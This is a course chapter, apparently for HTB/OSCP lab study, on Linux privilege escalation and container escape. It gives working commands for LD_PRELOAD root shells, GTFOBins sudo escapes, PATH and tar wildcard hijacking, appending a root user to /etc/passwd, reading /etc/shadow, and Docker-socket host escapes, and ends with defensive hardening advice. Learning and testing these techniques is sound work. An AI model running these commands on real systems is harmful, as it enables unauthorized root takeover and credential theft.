---
title: "Linux Privilege Escalation & Container Escape Basics"
description: "Structured Linux local privilege escalation methodology: sudo/GTFOBins, SUID/SGID, capabilities, cron jobs, PATH/wildcard hijacking, NFS, internal services, kernel exploits, and Docker/LXD escapes."
chapter: 6
phase: "Privilege Escalation"
difficulty: "intermediate"
order: 6
tags: ["linux", "privesc", "suid", "sudo", "capabilities", "cron", "docker"]
relatedLinks:
  - label: "DevHub — HTB Walkthrough"
    href: "/labs/devhub/"
  - label: "Reactor — Easy Linux Notes"
    href: "/labs/reactor/"
---

## Mental Model

Linux privilege escalation boils down to discovering **where a root-privileged context trusts user-controlled input**—a binary, a script, a library search path, a socket, a capability, or an exposed internal API (as seen in the [DevHub walkthrough](/labs/devhub/) with JupyterLab and a root-owned localhost API).

---

## 1. Systematic Manual Enumeration

```bash
id; whoami; groups
uname -a; cat /etc/os-release
sudo -l 2>/dev/null
ss -lntp                                  # Look for localhost-only admin services!
ps auxf                                   # Check cmdline args for leaked tokens/keys
find / -perm -4000 -type f 2>/dev/null    # SUID binaries
getcap -r / 2>/dev/null                   # Linux file capabilities
cat /etc/crontab; ls -la /etc/cron.*      # Scheduled root jobs
ls -la /home /opt /var/www /var/backups
env                                       # Check PATH, LD_PRELOAD, secrets
```

### Automated Survey Scripts

- **`linpeas.sh`**: Highlights writable service paths, capabilities, CVEs, exposed secrets, and Docker sockets.
- **`pspy64`**: Monitors short-lived root cron jobs and scripts **without requiring root privileges**.
- **`linux-exploit-suggester.sh`**: Maps kernel version to candidate local exploits.

---

## 2. Sudo Abuse & GTFOBins

Always check `sudo -l` first. Pay attention to **`LD_PRELOAD`**, **`NOPASSWD`**, and **wildcards**.

```bash
# If env_keep+=LD_PRELOAD is set with any allowed sudo command:
# Compile shared object (/tmp/shell.c):
#   #include <stdio.h>
#   #include <stdlib.h>
#   void _init() { unsetenv("LD_PRELOAD"); setresuid(0,0,0); system("/bin/bash -p"); }
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so <ALLOWED_CMD>

# Common GTFOBins escapes:
sudo find . -exec /bin/sh \; -quit
sudo awk 'BEGIN {system("/bin/sh")}'
sudo vim -c ':!/bin/sh'
sudo python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

---

## 3. SUID / SGID Binaries & Shared Library Hijacking

If a custom SUID root binary calls an unqualified command (e.g., `system("service apache2 restart")`), hijack `PATH`:

```bash
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/service && chmod +x /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/custom-suid
```

If an SUID binary loads a missing shared library (`ldd /path/to/bin` shows `not found` or `RUNPATH` points to a writable directory), compile a malicious `.so` using `__attribute__((constructor))` and place it there.

---

## 4. Linux File Capabilities (`getcap`)

Capabilities split root privileges into granular flags. Certain capabilities are effectively **instant root**:

| Capability | Escape Command |
|---|---|
| **`cap_setuid+ep`** (on `python3`/`perl`/`node`) | `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'` |
| **`cap_dac_read_search+ep`** (on `tar`) | Read `/etc/shadow` or `/root/.ssh/id_rsa` directly |
| **`cap_dac_override+ep`** | Write directly to `/etc/passwd` or `/etc/sudoers` |

---

## 5. Cron Jobs & Wildcard Injection

Check `/etc/crontab`, `/etc/cron.d/*`, and `systemctl list-timers`.

- **Writable Script**: Append a reverse shell or `chmod +s /bin/bash`.
- **Tar Wildcard Injection**: If root runs `tar czf /backup/out.tar.gz *` inside a directory you can write to:

```bash
echo '#!/bin/bash\nchmod +s /bin/bash' > shell.sh && chmod +x shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
```

---

## 6. Local Services, Passwords & Writable `/etc/passwd`

- **Internal APIs & Sockets**: Inspect `ss -lntp` and `ps aux`. Root-owned Flask/Jupyter/MCP/Redis services bound to `127.0.0.1` frequently trust local traffic or leak API tokens in `/proc/<PID>/cmdline`.
- **Writable `/etc/passwd`**: Generate a SHA-512 hash (`openssl passwd -6 'Pass123!'`) and append `r00t:<HASH>:0:0:root:/root:/bin/bash`, then `su r00t`.
- **NFS `no_root_squash`**: Mount from an attacker machine where you are `root`, copy `/bin/bash` onto the share, run `chmod +s`, and execute as a normal user on the target (`/tmp/bash -p`).

---

## 7. Group-Based & Container Escapes (`docker`, `lxd`)

If `id` shows membership in **`docker`**, **`lxd`**, or **`disk`**:

```bash
# Docker group -> instant root on host filesystem
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/sh
```

```bash
# Writable /var/run/docker.sock inside a container -> host escape via curl
curl --unix-socket /var/run/docker.sock -X POST -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["chroot","/host","/bin/sh"],"Binds":["/:/host"]}' \
  http://localhost/containers/create
```

> **Warning:** Kernel exploits (Dirty COW, Dirty Pipe, OverlayFS/PwnKit `CVE-2021-4034`, Baron Samedit `CVE-2021-3156`) should be verified against exact kernel/package versions and tested safely before execution to avoid panicking the host.

---

## 8. Defensive Detection & Hardening

- Deploy `auditd` rules monitoring `execve` by `uid=0` spawned from web/service users, modifications to `/etc/passwd`, `/etc/sudoers`, and `/etc/cron*`.
- Avoid putting secrets in process command lines (they are readable via `/proc/<PID>/cmdline`).
- Never assign `docker` or `lxd` groups to untrusted service accounts.
- Enforce `root_squash` on NFS exports and restrict `sudo` entries with absolute paths and `NOEXEC` where appropriate.

---

## 9. HTB / THM / OSCP Linux PrivEsc Exam Checklist

1. Always run **`sudo -l`**, **`id`**, **`ss -lntp`**, and **`ps auxf`** first — half of all modern HTB/THM boxes fall here (see [DevHub](/labs/devhub/) & [Reactor](/labs/reactor/)).
2. Inspect **SUID/SGID** (`find / -perm -4000 2>/dev/null`) and **capabilities** (`getcap -r / 2>/dev/null`) and cross-check every custom binary against GTFOBins.
3. Run **`pspy64`** for 2–3 minutes to catch hidden cron jobs or root scripts running on intervals.
4. Search `/opt`, `/var/www`, `/var/backups`, and user home dirs for `.db`/`.sqlite`, `.env`, `.git`, SSH keys, and config backups.
5. Check writable bind mounts, `/var/run/docker.sock`, and `docker`/`lxd`/`disk` group memberships.
6. Only attempt kernel exploits (DirtyPipe, PwnKit, OverlayFS) once exact versions are verified and other paths are exhausted.

---

## Next Step

After achieving elevated access on Windows or Linux, continue to **Chapter 07: Credential Harvesting, Dumping & Offline Password Cracking**.
